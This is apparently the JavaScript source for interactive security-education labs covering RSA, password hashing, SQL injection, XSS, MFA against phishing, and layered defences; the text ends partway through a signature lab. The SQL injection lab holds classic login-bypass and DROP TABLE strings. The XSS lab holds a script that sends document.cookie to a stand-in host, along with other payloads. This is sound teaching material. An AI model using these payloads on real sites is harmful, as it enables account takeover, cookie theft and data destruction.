/* Security track — hands-on live labs. Engine: LL.renderLab in assets/js/player.js.
 * Everything runs locally in the page: nothing typed here is sent anywhere, and the XSS
 * lab only inspects markup in an inert parser — it never executes it. */
window.LL_LABS = window.LL_LABS || {};
(function () {
  'use strict';
  var LABS = window.LL_LABS;

  /* ---- tiny local drawing kit ---- */
  function kit(L) {
    var K = {};
    K.T = function (x, y, s, o) {
      o = o || {};
      var st = 'font-size:' + (o.fs || 15) + 'px;' + (o.c ? 'fill:' + o.c + ';' : '') + (o.w ? 'font-weight:' + o.w + ';' : '') + (o.mono ? 'font-family:var(--mono);' : '');
      var e = L.svg('text', { x: x, y: y, 'text-anchor': o.a || 'start', 'dominant-baseline': o.b || 'auto', style: st }, o.p || K.p);
      e.textContent = s; return e;
    };
    K.R = function (x, y, w, h, o) {
      o = o || {};
      return L.svg('rect', { x: x, y: y, width: Math.max(0, w), height: Math.max(0, h), rx: o.rx == null ? 8 : o.rx,
        style: 'fill:' + (o.f || 'var(--surface)') + ';stroke:' + (o.s || 'var(--line-strong)') + ';stroke-width:' + (o.sw == null ? 1.5 : o.sw) + ';' + (o.fo != null ? 'fill-opacity:' + o.fo + ';' : '') }, o.p || K.p);
    };
    K.Ln = function (x1, y1, x2, y2, o) {
      o = o || {};
      return L.svg('line', { x1: x1, y1: y1, x2: x2, y2: y2, style: 'stroke:' + (o.s || 'var(--line-strong)') + ';stroke-width:' + (o.sw || 2) + ';' + (o.d ? 'stroke-dasharray:' + o.d + ';' : '') + (o.op != null ? 'opacity:' + o.op : '') }, o.p || K.p);
    };
    K.C = function (cx, cy, r, o) {
      o = o || {};
      return L.svg('circle', { cx: cx, cy: cy, r: r, style: 'fill:' + (o.f || L.color('blue')) + ';stroke:' + (o.s || 'var(--surface)') + ';stroke-width:' + (o.sw == null ? 2 : o.sw) }, o.p || K.p);
    };
    K.P = function (d, o) {
      o = o || {};
      return L.svg('path', { d: d, style: 'fill:' + (o.f || 'none') + ';stroke:' + (o.s || L.color('blue')) + ';stroke-width:' + (o.sw || 2.5) + ';stroke-linejoin:round;' + (o.d ? 'stroke-dasharray:' + o.d + ';' : '') + (o.fo != null ? 'fill-opacity:' + o.fo : '') }, o.p || K.p);
    };
    K.G = function (p) { return L.svg('g', {}, p); };
    return K;
  }
  var red = '#D3261F', blue = '#3B7DD8', amber = '#E8962E', purple = '#9B5FC0', teal = '#0FA38F', green = '#2E9E4F';
  var MUTED = 'var(--muted)';
  /* a text field in the control panel (redraws on every keystroke) */
  function textIn(L, label, value) {
    var w = document.createElement('label'); w.className = 'lab-f';
    w.innerHTML = '<span class="lab-l"><span>' + label + '</span></span><input class="lb-in" spellcheck="false" autocomplete="off">';
    L.panel.appendChild(w);
    var i = w.querySelector('input'); i.value = value; i.setAttribute('aria-label', label);
    i.addEventListener('input', L.update);
    return i;
  }
  var esc = function (t) { return String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); };
  var sm = function (t) { return '<span class="lb-sm">' + t + '</span>'; };
  var chunk = function (s, n) { var out = []; for (var i = 0; i < s.length; i += n) out.push(s.slice(i, i + n)); return out.length ? out : ['']; };
  var modpow = function (b, e, m) { b = BigInt(b); e = BigInt(e); m = BigInt(m); var r = 1n; b %= m; while (e > 0n) { if (e & 1n) r = r * b % m; b = b * b % m; e >>= 1n; } return Number(r); };
  var egcdInv = function (a, m) { var m0 = m, x0 = 0, x1 = 1; if (m === 1) return 0; while (a > 1) { var q = Math.floor(a / m), t = m; m = a % m; a = t; t = x0; x0 = x1 - q * x0; x1 = t; } return x1 < 0 ? x1 + m0 : x1; };
  var gcd = function (a, b) { while (b) { var t = b; b = a % b; a = t; } return a; };
  var fmtTime = function (s) {
    if (!isFinite(s)) return 'forever';
    if (s < 1) return 'instantly';
    var u = [[31557600e9, 'billion years'], [31557600e6, 'million years'], [31557600, 'years'], [86400, 'days'], [3600, 'hours'], [60, 'minutes'], [1, 'seconds']];
    for (var i = 0; i < u.length; i++) if (s >= u[i][0]) { var v = s / u[i][0]; return (v >= 100 ? Math.round(v).toLocaleString() : v.toFixed(1)) + ' ' + u[i][1]; }
    return s.toFixed(1) + ' seconds';
  };

  /* ======================= Encryption: key counts + toy RSA ======================= */
  LABS['encryption'] = {
    title: 'Count the keys, then encrypt with a toy RSA key pair',
    goal: 'Add people to see why shared keys do not scale. Then pick primes and a message and run RSA by hand.',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var ppl = L.slider({ label: 'People who must talk privately', min: 2, max: 14, value: 6 });
      var P = [11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61];
      var pS = L.select({ label: 'Prime p', options: [[17, '17'], [23, '23'], [31, '31'], [61, '61']], value: 61 });
      var qS = L.select({ label: 'Prime q', options: [[19, '19'], [29, '29'], [43, '43'], [53, '53']], value: 53 });
      var msg = L.slider({ label: 'Message m (a number)', min: 2, max: 999, value: 65 });
      var oSym = L.out('Shared keys needed'), oAsym = L.out('Key pairs needed'), oC = L.out('Ciphertext c'), oD = L.out('Decrypted');
      void P;
      L.on(function () {
        g.innerHTML = '';
        var n = ppl.value, R = 110, cx = 170, cy = 175;
        var pts = []; for (var i = 0; i < n; i++) { var a = -Math.PI / 2 + i / n * 2 * Math.PI; pts.push([cx + R * Math.cos(a), cy + R * Math.sin(a)]); }
        for (var i2 = 0; i2 < n; i2++) for (var j = i2 + 1; j < n; j++) K.Ln(pts[i2][0], pts[i2][1], pts[j][0], pts[j][1], { s: amber, sw: 1.6, op: 0.75 });
        pts.forEach(function (p) { K.C(p[0], p[1], 11, { f: blue }); });
        K.T(cx, 28, 'Symmetric: one secret per pair', { a: 'middle', fs: 15, w: 800 });
        K.T(cx, 322, n + ' people → ' + (n * (n - 1) / 2) + ' shared keys', { a: 'middle', fs: 15, w: 700, c: amber });
        /* RSA */
        var p = +pS.value, q = +qS.value, N = p * q, phi = (p - 1) * (q - 1), e = 17;
        while (gcd(e, phi) !== 1) e += 2;
        var d = egcdInv(e, phi), m = Math.min(msg.value, N - 1), c = modpow(m, e, N), back = modpow(c, d, N);
        var x = 380;
        K.R(x, 14, 400, 316, { f: 'var(--surface)', s: 'var(--line-strong)' });
        K.T(x + 20, 42, 'Asymmetric: toy RSA', { fs: 15, w: 800 });
        var rows = [
          ['n = p × q', p + ' × ' + q + ' = ' + N, 'var(--text)'],
          ['φ = (p−1)(q−1)', String(phi), 'var(--text)'],
          ['public key (e, n)', '(' + e + ', ' + N + ')', teal],
          ['private key d', d + '   (e·d ≡ 1 mod φ)', red],
          ['encrypt  c = mᵉ mod n', m + '^' + e + ' mod ' + N + ' = ' + c, blue],
          ['decrypt  m = cᵈ mod n', c + '^' + d + ' mod ' + N + ' = ' + back, back === m ? green : red]
        ];
        rows.forEach(function (r, k) {
          K.T(x + 20, 80 + k * 42, r[0], { fs: 14, c: MUTED });
          K.T(x + 20, 99 + k * 42, r[1], { fs: 15, w: 700, mono: 1, c: r[2] });
        });
        oSym.set(n * (n - 1) / 2, n > 6 ? 'bad' : ''); oAsym.set(n, 'good'); oC.set(c); oD.set(back, back === m ? 'good' : 'bad');
        L.say('Shared keys grow as <b>n(n−1)/2</b> (' + (n * (n - 1) / 2) + ' for ' + n + ' people); key pairs grow as <b>n</b>. Anyone can encrypt with (' + e + ', ' + N + '); only <b>d = ' + d + '</b> decrypts. Real keys use primes ~300 digits long.' + (msg.value >= N ? ' (m was capped below n.)' : ''));
      });
    }
  };

  /* ======================= Password hashing ======================= */
  LABS['password-hashing'] = {
    title: 'Hash a password and estimate how long it survives a GPU attack',
    goal: 'Type a password, choose the hash, and move the bcrypt cost. Turn the salt off to see why it matters.',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var pw = textIn(L, 'Password (stays in your browser)', 'sunshine2024');
      var alg = L.select({ label: 'Hash function', options: [['md5', 'MD5'], ['sha', 'SHA-256'], ['bcrypt', 'bcrypt']], value: 'sha' });
      var cost = L.slider({ label: 'bcrypt cost factor', min: 4, max: 16, value: 12, fmt: function (v) { return v + ' (2^' + v + ')'; } });
      var salt = L.check({ label: 'Unique salt per user', value: true });
      var oSpace = L.out('Guesses needed'), oRate = L.out('GPU guesses / s'), oTime = L.out('Time to crack'), oLen = L.out('Length · charset');
      var COMMON = ['123456', 'password', '12345678', 'qwerty', '123456789', '12345', 'iloveyou', '111111', 'abc123', 'sunshine', 'letmein', 'monkey', 'dragon', 'football', 'admin', 'welcome'];
      var hashes = { a: '', b: '' }, ver = 0;
      function hex(buf) { return Array.prototype.map.call(new Uint8Array(buf), function (x) { return ('0' + x.toString(16)).slice(-2); }).join(''); }
      function digest(s) { return crypto.subtle ? crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)).then(hex) : Promise.resolve('(needs HTTPS)'); }
      L.on(function () {
        var v = pw.value, my = ++ver;
        /* real SHA-256 of salt + password for two users who chose the same password */
        Promise.all([digest((salt.value ? 'x9Qe' : '') + v), digest((salt.value ? 'Lm2b' : '') + v)]).then(function (h) {
          if (my !== ver) return; hashes.a = h[0]; hashes.b = h[1]; draw();
        });
        draw();
      });
      function draw() {
        g.innerHTML = '';
        var v = pw.value, cs = 0;
        if (/[a-z]/.test(v)) cs += 26; if (/[A-Z]/.test(v)) cs += 26; if (/\d/.test(v)) cs += 10; if (/[^a-zA-Z\d]/.test(v)) cs += 33;
        var base = v.toLowerCase().replace(/[\d!@#$%^&*._-]+$/, '');
        var dict = COMMON.indexOf(v.toLowerCase()) !== -1 || COMMON.indexOf(base) !== -1;
        var space = dict ? 1e6 : Math.pow(Math.max(cs, 1), v.length);
        var rate = alg.value === 'md5' ? 1.6e11 : alg.value === 'sha' ? 2.2e10 : 1.8e5 * Math.pow(2, 5 - cost.value);
        var secs = space / 2 / rate;
        K.T(30, 36, 'Stored in the database', { fs: 15, w: 800 });
        [['alice', hashes.a, salt.value ? 'x9Qe' : '—'], ['bob', hashes.b, salt.value ? 'Lm2b' : '—']].forEach(function (u, i) {
          var y = 62 + i * 70;
          K.R(30, y, 740, 58, { f: 'var(--surface)' });
          K.T(46, y + 24, u[0], { fs: 15, w: 800 });
          K.T(46, y + 46, 'salt ' + u[2], { fs: 14, mono: 1, c: MUTED });
          K.T(170, y + 24, alg.value === 'bcrypt' ? '$2b$' + cost.value + '$…' : alg.value === 'md5' ? 'md5:' : 'sha256:', { fs: 14, mono: 1, c: MUTED });
          K.T(170, y + 46, (u[1] || '…').slice(0, 64), { fs: 14, mono: 1, c: hashes.a && hashes.a === hashes.b ? red : blue });
        });
        K.T(30, 222, hashes.a && hashes.a === hashes.b ? 'Same password → same hash: crack one, crack both (and rainbow tables work).' : 'Same password, different salts → completely different hashes.', { fs: 15, w: 700, c: hashes.a === hashes.b ? red : green });
        /* time bar on a log scale: 1 s … 1e12 years */
        var lg = Math.log10(Math.max(secs, 1e-3)), mx = Math.log10(3.15e19), x0 = 30, W = 740;
        K.R(x0, 250, W, 26, { f: 'var(--surface-2)', s: 'none', rx: 13 });
        var frac = Math.max(0.02, Math.min(1, (lg + 3) / (mx + 3)));
        K.R(x0, 250, W * frac, 26, { f: frac < 0.3 ? red : frac < 0.55 ? amber : green, s: 'none', rx: 13 });
        [['1 s', 0], ['1 day', 4.94], ['1 year', 7.5], ['1M years', 13.5], ['1T years', 19.5]].forEach(function (t) {
          var x = x0 + W * (t[1] + 3) / (mx + 3); K.T(Math.min(x, 760), 302, t[0], { a: 'middle', fs: 14, c: MUTED });
        });
        oSpace.set(sm(dict ? 'in a wordlist' : space < 1e15 ? Math.round(space).toLocaleString() : space.toExponential(1)), dict ? 'bad' : '');
        oRate.set(sm(rate >= 1e6 ? rate.toExponential(1) : Math.round(rate).toLocaleString()));
        oTime.set(sm(fmtTime(secs)), secs < 86400 * 30 ? 'bad' : secs < 3.15e9 ? 'warn' : 'good');
        oLen.set(v.length + ' · ' + cs);
        L.say(dict
          ? '<b>' + esc(v) + '</b> is (based on) a common password: attackers try wordlists first, so the hash speed barely matters.'
          : alg.value !== 'bcrypt'
            ? 'Fast hashes let one GPU try <b>' + rate.toExponential(1) + '</b> guesses per second. Switch to <b>bcrypt</b> and raise the cost.'
            : 'Each +1 on the bcrypt cost <b>doubles</b> the work per guess — for you once per login, for the attacker on every guess.');
      }
    }
  };

  /* ======================= SQL injection: real mini SQL evaluator ======================= */
  LABS['sql-injection'] = {
    title: 'Attack a login form, then fix it with placeholders',
    goal: 'Try the attack buttons, or type your own input. Then switch to a parameterized query.',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var mode = L.select({ label: 'Query style', options: [['concat', 'String concatenation'], ['param', 'Parameterized']], value: 'concat' });
      var user = textIn(L, 'Username', 'alice');
      var pass = textIn(L, 'Password', 'wrong');
      var USERS0 = [['alice', 'w0nderland', 'user'], ['bob', 'builder!', 'user'], ['admin', 'S3cret#', 'admin']];
      var users = USERS0.slice(), dropped = false;
      L.button("' OR '1'='1", function () { user.value = "x' OR '1'='1"; pass.value = "x' OR '1'='1"; L.update(); });
      L.button("admin'--", function () { user.value = "admin'--"; pass.value = 'anything'; L.update(); });
      L.button('DROP TABLE', function () { user.value = "x'; DROP TABLE users;--"; pass.value = ''; L.update(); });
      L.button('Reset table', function () { users = USERS0.slice(); dropped = false; user.value = 'alice'; pass.value = 'wrong'; L.update(); });
      var oRows = L.out('Rows returned'), oLogin = L.out('Logged in as'), oStmt = L.out('Statements run');
      /* --- a tiny SQL subset: SELECT * FROM users WHERE <expr>; DROP TABLE users; comments -- --- */
      function lex(src) {
        var t = [], i = 0;
        while (i < src.length) {
          var ch = src[i];
          if (/\s/.test(ch)) { i++; continue; }
          if (ch === '-' && src[i + 1] === '-') break;              /* comment: ignore the rest */
          if (ch === "'") { var j = i + 1, s = ''; while (j < src.length && src[j] !== "'") s += src[j++]; if (j >= src.length) throw new Error('unterminated string'); t.push(['str', s]); i = j + 1; continue; }
          if (/[0-9]/.test(ch)) { var n = ''; while (/[0-9]/.test(src[i] || '')) n += src[i++]; t.push(['str', n]); continue; }
          if (/[A-Za-z_*]/.test(ch)) { var w = ''; while (/[A-Za-z_0-9*]/.test(src[i] || '')) w += src[i++]; t.push(['id', w]); continue; }
          if ('=();'.indexOf(ch) !== -1) { t.push(['op', ch]); i++; continue; }
          throw new Error('unexpected ' + ch);
        }
        return t;
      }
      function run(src) {
        var t = lex(src), k = 0, out = { rows: null, stmts: 0, dropped: false };
        var peek = function () { return t[k] || ['eof', '']; }, kw = function (w) { var p = peek(); return p[0] === 'id' && p[1].toUpperCase() === w; };
        var need = function (w) { if (!kw(w)) throw new Error('expected ' + w); k++; };
        function atom(row) {
          var p = t[k++] || ['eof'];
          if (p[0] === 'str') return p[1];
          if (p[0] === 'op' && p[1] === '(') { var v = or(row); k++; return v; }
          if (p[0] === 'id') { var col = { name: 0, pw: 1, role: 2 }[p[1].toLowerCase()]; if (col === undefined) throw new Error('no column ' + p[1]); return row[col]; }
          throw new Error('syntax error');
        }
        function cmp(row) { var a = atom(row); if (peek()[1] === '=') { k++; var b = atom(row); return String(a) === String(b); } return !!a; }
        function and(row) { var v = cmp(row); while (kw('AND')) { k++; var r = cmp(row); v = v && r; } return v; }
        function or(row) { var v = and(row); while (kw('OR')) { k++; var r = and(row); v = v || r; } return v; }
        while (k < t.length) {
          if (peek()[1] === ';') { k++; continue; }
          if (kw('SELECT')) {
            k++; k++; need('FROM'); need('USERS');
            if (dropped) throw new Error('table users does not exist');
            need('WHERE');
            var start = k, rows = [];
            users.forEach(function (r) { k = start; if (or(r)) rows.push(r); });
            if (users.length === 0) or(['', '', '']);
            out.rows = rows; out.stmts++;
          } else if (kw('DROP')) { k++; need('TABLE'); k++; out.dropped = true; out.stmts++; }
          else throw new Error('syntax error near ' + peek()[1]);
        }
        return out;
      }
      L.on(function () {
        g.innerHTML = '';
        var u = user.value, p = pass.value, res, err = null, sqlText;
        if (mode.value === 'concat') {
          sqlText = "SELECT * FROM users WHERE name = '" + u + "' AND pw = '" + p + "'";
          try { res = run(sqlText); if (res.dropped) { dropped = true; users = []; } } catch (e) { err = e.message; }
        } else {
          sqlText = 'SELECT * FROM users WHERE name = ? AND pw = ?';
          res = dropped ? null : { rows: users.filter(function (r) { return r[0] === u && r[1] === p; }), stmts: 1 };
          if (dropped) err = 'table users does not exist';
        }
        K.T(24, 34, mode.value === 'concat' ? 'The database receives this SQL:' : 'SQL is fixed; values travel separately:', { fs: 15, w: 800 });
        K.R(24, 46, 752, mode.value === 'concat' ? 88 : 100, { f: '#141a2e', s: 'none' });
        var lines = chunk(sqlText, 68);
        var tail = sqlText.indexOf("'" + u + "'") !== -1 ? sqlText.indexOf(u) : -1;
        lines.slice(0, 3).forEach(function (ln, i) { K.T(40, 72 + i * 22, ln, { fs: 14, mono: 1, c: '#e9eefc' }); });
        if (mode.value === 'param') {
          K.T(40, 116, 'bind ?1 = ' + JSON.stringify(u), { fs: 14, mono: 1, c: '#7fd6c4' });
          K.T(40, 136, 'bind ?2 = ' + JSON.stringify(p), { fs: 14, mono: 1, c: '#7fd6c4' });
        }
        void tail;
        var injected = mode.value === 'concat' && /['\-;]/.test(u + p);
        if (injected) K.T(24, 160, '⚠ your input contains quote / comment characters — it is rewriting the query', { fs: 14, w: 700, c: red });
        /* table */
        var ty = 180;
        K.T(24, ty + 10, dropped ? 'Table users: DROPPED' : 'Table users', { fs: 15, w: 800, c: dropped ? red : 'var(--text)' });
        USERS0.forEach(function (r, i) {
          var hit = res && res.rows && res.rows.some(function (x) { return x[0] === r[0]; });
          var y = ty + 24 + i * 34;
          K.R(24, y, 400, 28, { f: hit ? amber : 'var(--surface)', fo: hit ? 0.3 : 1, s: dropped ? red : 'var(--line-strong)', rx: 6 });
          K.T(36, y + 19, r[0], { fs: 14, mono: 1, w: 700, c: dropped ? MUTED : 'var(--text)' }); K.T(150, y + 19, r[1], { fs: 14, mono: 1, c: MUTED }); K.T(300, y + 19, r[2], { fs: 14, mono: 1, c: MUTED });
        });
        var rows = res && res.rows ? res.rows.length : 0, who = rows ? res.rows[0][0] : null;
        var inj = mode.value === 'concat' && /'/.test(u + p), bad = who && inj;
        K.R(450, ty + 24, 326, 96, { f: who ? (bad ? red : green) : 'var(--surface-2)', fo: who ? 0.15 : 1, s: who ? (bad ? red : green) : 'var(--line-strong)' });
        K.T(613, ty + 62, err ? 'Error' : bad ? 'Bypassed login!' : who ? 'Login OK' : 'Login failed', { a: 'middle', fs: 18, w: 800, c: err ? red : who ? (bad ? red : green) : MUTED });
        K.T(613, ty + 88, err ? err.slice(0, 34) : who ? 'as ' + who : 'no matching row', { a: 'middle', fs: 14, c: MUTED });
        oRows.set(err ? '–' : rows); oLogin.set(who || '–', bad ? 'bad' : who ? 'good' : ''); oStmt.set(err ? 'error' : res.stmts, res && res.stmts > 1 ? 'bad' : '');
        L.say(mode.value === 'param'
          ? 'With placeholders the input is <b>only ever data</b>: <code>' + esc(u.slice(0, 30)) + '</code> is compared as a literal name, so the trick finds no user.'
          : dropped ? 'Your input ended the SELECT and ran a <b>second statement</b> — the table is gone. Press <b>Reset table</b>.'
            : bad ? 'Injected! The quote closed the string and your input became <b>SQL code</b> — you are logged in as <b>' + who + '</b> without the password.'
              : 'Normal input: the query works as intended. Now try one of the attack buttons.');
      });
    }
  };

  /* ======================= XSS: inspect what the page would do ======================= */
  LABS['xss'] = {
    title: 'Post a comment and see what other visitors\' browsers would run',
    goal: 'Type a comment or use an attack button. Toggle output encoding and a Content-Security-Policy. Nothing here is ever executed.',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var txt = textIn(L, 'Comment', 'Great post! <b>Thanks</b>');
      var enc = L.check({ label: 'Encode output (HTML-escape)', value: false });
      var csp = L.check({ label: "CSP: script-src 'self'", value: false });
      L.button('&lt;script&gt;', function () { txt.value = '<script>fetch("//evil.test?c="+document.cookie)</script>'; L.update(); });
      L.button('img onerror', function () { txt.value = '<img src=x onerror="alert(document.cookie)">'; L.update(); });
      L.button('javascript: link', function () { txt.value = '<a href="javascript:steal()">win a prize</a>'; L.update(); });
      var oHtml = L.out('Elements created'), oRun = L.out('Script would run'), oCookie = L.out('Cookie exposed');
      var escH = function (s) { return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;'); };
      L.on(function () {
        g.innerHTML = '';
        var raw = txt.value, out = enc.value ? escH(raw) : raw;
        /* inert parse: DOMParser never runs scripts or handlers */
        var doc = new DOMParser().parseFromString('<body>' + out + '</body>', 'text/html');
        var els = doc.body.querySelectorAll('*'), threats = [];
        els.forEach(function (e) {
          if (e.tagName === 'SCRIPT') threats.push(['inline <script>', 'inline']);
          Array.prototype.forEach.call(e.attributes, function (a) {
            if (/^on/i.test(a.name)) threats.push(['event handler ' + a.name, 'inline']);
            if (/^(href|src|action)$/i.test(a.name) && /^\s*javascript:/i.test(a.value)) threats.push(['javascript: URL', 'inline']);
          });
        });
        var runs = threats.length > 0 && !csp.value;
        K.T(24, 34, 'HTML the server sends to every visitor:', { fs: 15, w: 800 });
        K.R(24, 46, 752, 76, { f: '#141a2e', s: 'none' });
        chunk(out, 70).slice(0, 3).forEach(function (ln, i) { K.T(40, 72 + i * 21, ln, { fs: 14, mono: 1, c: '#e9eefc' }); });
        K.T(24, 154, 'What the browser builds from it:', { fs: 15, w: 800 });
        K.R(24, 166, 752, 70, { f: 'var(--surface)' });
        var tags = Array.prototype.map.call(els, function (e) { return '<' + e.tagName.toLowerCase() + '>'; });
        K.T(40, 194, els.length ? tags.slice(0, 6).join('  ') + (tags.length > 6 ? ' …' : '') : 'plain text only — no elements', { fs: 15, mono: 1, w: 700, c: els.length ? blue : green });
        K.T(40, 220, 'text: ' + (doc.body.textContent || '').slice(0, 60), { fs: 14, c: MUTED });
        var col = !threats.length ? green : runs ? red : amber;
        K.R(24, 252, 752, 62, { f: col, fo: 0.13, s: col });
        K.T(40, 280, !threats.length ? 'Safe: nothing executable reached the page.' : runs ? 'XSS: ' + threats[0][0] + ' runs in every visitor\'s browser.' : 'Blocked by CSP: ' + threats[0][0] + ' is refused.', { fs: 16, w: 800, c: col });
        K.T(40, 302, !threats.length ? (enc.value ? 'Encoding turned < > into &lt; &gt; — shown as text, never parsed as tags.' : 'Harmless markup only.') : runs ? 'It can read cookies, act as the user, or rewrite the page.' : 'Defence in depth — but the real fix is still encoding the output.', { fs: 14, c: MUTED });
        oHtml.set(els.length); oRun.set(threats.length ? (runs ? 'yes' : 'blocked') : 'no', runs ? 'bad' : threats.length ? 'warn' : 'good');
        oCookie.set(runs && /cookie/i.test(raw) ? 'yes' : 'no', runs && /cookie/i.test(raw) ? 'bad' : 'good');
        L.say(enc.value ? '<b>Output encoding</b> makes the browser show the comment as text: <code>&amp;lt;script&amp;gt;</code> is drawn, not run.'
          : threats.length ? 'User text became <b>HTML</b>. Turn on <b>Encode output</b> — the fix belongs where data meets HTML.'
            : 'Raw HTML is accepted — harmless now, but try an attack button.');
      });
    }
  };

  /* ======================= Authentication: phishing vs MFA ======================= */
  LABS['authentication'] = {
    title: 'Phish 200 users and see what each second factor stops',
    goal: 'Change the phishing success rate, the second factor and the token lifetime.',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var phish = L.slider({ label: 'Users who type their password into the fake page', min: 0, max: 60, value: 20, fmt: function (v) { return v + '%'; } });
      var mfa = L.select({ label: 'Second factor', options: [['none', 'None'], ['sms', 'SMS code'], ['totp', 'App code'], ['key', 'Passkey']], value: 'none' });
      var life = L.slider({ label: 'Session token lifetime', min: 5, max: 1440, step: 5, value: 60, fmt: function (v) { return v >= 60 ? (v / 60).toFixed(v % 60 ? 1 : 0) + ' h' : v + ' min'; } });
      var oPw = L.out('Passwords stolen'), oIn = L.out('Accounts taken'), oWin = L.out('Stolen-token window'), oRate = L.out('Takeover rate');
      /* share of phished users whose 2nd factor the attacker also captures (real-time relay / SIM swap) */
      var BYPASS = { none: 1, sms: 0.4, totp: 0.25, key: 0 };
      L.on(function () {
        g.innerHTML = '';
        var rnd = L.rand(42), N = 200, stolen = 0, taken = 0;
        K.T(24, 30, '200 users, each dot is one person', { fs: 15, w: 800 });
        for (var i = 0; i < N; i++) {
          var r1 = rnd(), r2 = rnd(), col = '#8A7A70', st = 'safe';
          if (r1 * 100 < phish.value) { stolen++; st = 'pw'; col = amber; if (r2 < BYPASS[mfa.value]) { taken++; st = 'own'; col = red; } }
          var cx = 40 + (i % 25) * 22, cy = 56 + Math.floor(i / 25) * 22;
          K.C(cx, cy, 9, { f: col, sw: 1.5 }); void st;
        }
        [['not fooled', '#8A7A70'], ['password stolen, MFA held', amber], ['account taken', red]].forEach(function (l, i) {
          K.C(40, 248 + i * 24, 8, { f: l[1], sw: 1 }); K.T(56, 253 + i * 24, l[0], { fs: 14 });
        });
        /* token window bar */
        var x0 = 600, h = Math.min(1, life.value / 1440) * 200;
        K.T(680, 40, 'Token stays valid', { a: 'middle', fs: 14, w: 700 });
        K.R(650, 56, 60, 200, { f: 'var(--surface-2)', s: 'var(--line-strong)' });
        K.R(650, 256 - h, 60, h, { f: life.value > 240 ? red : life.value > 60 ? amber : green, s: 'none', rx: 6 });
        K.T(680, 280, life.value >= 60 ? (life.value / 60).toFixed(1) + ' h' : life.value + ' min', { a: 'middle', fs: 15, w: 800 });
        K.T(680, 300, 'if a token leaks', { a: 'middle', fs: 14, c: MUTED });
        void x0;
        oPw.set(stolen, stolen ? 'warn' : 'good'); oIn.set(taken, taken ? 'bad' : 'good');
        oWin.set(life.value >= 60 ? (life.value / 60).toFixed(1) + ' h' : life.value + ' min', life.value > 240 ? 'bad' : '');
        oRate.set((taken / N * 100).toFixed(1) + '%');
        L.say(mfa.value === 'none' ? 'Without a second factor <b>every stolen password is a stolen account</b> (' + taken + ' of 200).'
          : mfa.value === 'key' ? '<b>Passkeys</b> are bound to the real site, so a fake page gets nothing to relay: 0 accounts taken even though ' + stolen + ' passwords leaked.'
            : 'Codes help, but a fake page can <b>relay</b> them in real time: ' + taken + ' accounts still fell. Short token lifetimes limit the damage of any leak.');
      });
    }
  };

  /* ======================= Zero trust: layered defences ======================= */
  LABS['zero-trust'] = {
    title: 'Stack defences and fire 300 attacks at them',
    goal: 'Switch layers on and off and set how good each one is. Watch attacks fall through the holes.',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(), dots = K.G(); K.p = g;
      var LAY = [['Firewall', 60, blue], ['MFA', 70, purple], ['Least privilege', 50, teal], ['Segmentation', 50, amber], ['EDR', 60, green]];
      var on = LAY.map(function (l, i) { return L.check({ label: l[0] + ' (' + l[1] + '% catch)', value: i < 2 }); });
      var q = L.slider({ label: 'Each layer\'s quality', min: 0.5, max: 1.3, step: 0.05, value: 1, fmt: function (v) { return '×' + v.toFixed(2); } });
      var oB = L.out('Breach chance'), oN = L.out('Breaches / 300'), oL = L.out('Layers on');
      var XS = [180, 300, 420, 540, 660], atk = [], seed = 3;
      L.button('Fire again', function () { seed++; L.update(); }, { primary: true });
      function caught(l) { return Math.min(0.99, LAY[l][1] / 100 * q.value); }
      L.on(function () {
        g.innerHTML = ''; dots.innerHTML = '';
        K.T(40, 32, 'Attacker', { fs: 15, w: 800, c: red, p: g }); K.T(760, 32, 'Data', { a: 'end', fs: 15, w: 800, c: green, p: g });
        LAY.forEach(function (l, i) {
          var act = on[i].value;
          K.R(XS[i] - 9, 48, 18, 250, { f: act ? l[2] : 'var(--line)', fo: act ? 0.55 : 0.5, s: 'none', rx: 6, p: g });
          K.T(XS[i], 320, l[0].split(' ')[0], { a: 'middle', fs: 14, w: 700, c: act ? 'var(--text)' : MUTED, p: g });
        });
        K.R(735, 140, 40, 60, { f: green, fo: 0.25, s: green, p: g });
        var rnd = L.rand(seed), breaches = 0, pAll = 1;
        LAY.forEach(function (l, i) { if (on[i].value) pAll *= 1 - caught(i); });
        atk = [];
        for (var a = 0; a < 300; a++) {
          var stop = 9;
          for (var i = 0; i < 5; i++) if (on[i].value && rnd() < caught(i)) { stop = i; break; }
          if (stop === 9) breaches++;
          var y = 56 + rnd() * 236;
          atk.push({ x: 40 - rnd() * 500, y: y, stop: stop === 9 ? 738 + rnd() * 32 : XS[stop] - 14 - rnd() * 60, el: K.C(-20, y, 4.5, { f: stop === 9 ? red : '#8A7A70', sw: 0, p: dots }) });
        }
        oB.set((pAll * 100).toFixed(1) + '%', pAll < 0.05 ? 'good' : pAll < 0.25 ? 'warn' : 'bad'); oN.set(breaches, breaches ? 'bad' : 'good');
        oL.set(on.filter(function (t) { return t.value; }).length + ' / 5');
        L.say('Every layer has holes, but they rarely line up: breach chance = <b>product</b> of the miss rates = ' + (pAll * 100).toFixed(1) + '%. Zero trust assumes the outer wall <b>will</b> be passed and checks again inside.');
      });
      L.loop(function (dt) {
        atk.forEach(function (d) { if (d.x < d.stop) { d.x = Math.min(d.stop, d.x + dt * 260); d.el.setAttribute('cx', d.x); } });
      });
    }
  };

  /* ======================= Digital signatures (toy RSA) ======================= */
  LABS['pki-signatures'] = {
    title: 'Sign a message, then tamper with it',
    goal: 'Edit the message after it was signed, or let an attacker re-sign with their own key.',
    h: 320,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var msgIn = textIn(L, 'Message to sign', 'Pay Bob 100');
      var signed = 'Pay Bob 100';
      L.button('Sign current text', function () { signed = msgIn.value; L.update(); }, { primary: true });
      var who = L.select({ label: 'Signature made with', options: [['alice', "Alice's private key"], ['mallory', "Mallory's key"]], value: 'alice' });
      var oH = L.out('hash(message)'), oS = L.out('Signature'), oV = L.out('Verify with Alice\'s public key');
